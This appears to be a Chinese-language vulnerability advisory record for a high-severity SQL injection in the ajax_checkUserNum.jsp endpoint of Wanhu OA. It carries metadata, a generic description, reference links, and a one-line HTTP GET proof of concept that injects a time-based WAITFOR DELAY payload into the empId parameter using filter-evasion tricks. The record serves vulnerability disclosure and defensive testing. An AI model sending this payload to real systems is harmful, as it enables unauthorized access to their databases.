---
title: 万户OA ajax_checkUserNum.jsp SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 万户
product: 万户OA
published: '2025-01-06'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/720261e4-8d49-4eeb-99bb-1fd0d94a1be1
biupoc_url: https://poc.biu.life/ti/Y4m8zfW1cWPxXtYN-JqtPVegLmIcnljN9N0k09YzjAoqVr4C-hqdV-XDkkH_5ydnCIDOKUSaz_gzFdD_f7-iQ8t1AXL3IoA
references:
- https://mrxn.net/jswz/defaultroot-ezOFFICE-ajax_checkUserNum-sqli.html
- https://www.secevery.com/toBugInfo?id=1876220894349410306
- https://www.ddpoc.com/DVB-2023-5806.html
- https://github.com/Mr-xn/Penetration_Testing_POC
---

# 万户OA ajax_checkUserNum.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Y4m8zfW1cWPxXtYN-JqtPVegLmIcnljN9N0k09YzjAoqVr4C-hqdV-XDkkH_5ydnCIDOKUSaz_gzFdD_f7-iQ8t1AXL3IoA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：万户OA
- **收录日期**：2025-01-06
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /defaultroot/modules/hrm/hr/employee/ajax_checkUserNum.jsp;.js?add=0&empId=1%1eWAITFOR%1eDELAY%1e'0:0:5' HTTP/1.1
```

独立文件：[`pocs/2025/2025_万户oa-ajax-checkusernum-jsp-sql注入漏洞.http`](../../pocs/2025/2025_万户oa-ajax-checkusernum-jsp-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/720261e4-8d49-4eeb-99bb-1fd0d94a1be1
- https://mrxn.net/jswz/defaultroot-ezOFFICE-ajax_checkUserNum-sqli.html
- https://www.secevery.com/toBugInfo?id=1876220894349410306
- https://www.ddpoc.com/DVB-2023-5806.html
- https://github.com/Mr-xn/Penetration_Testing_POC
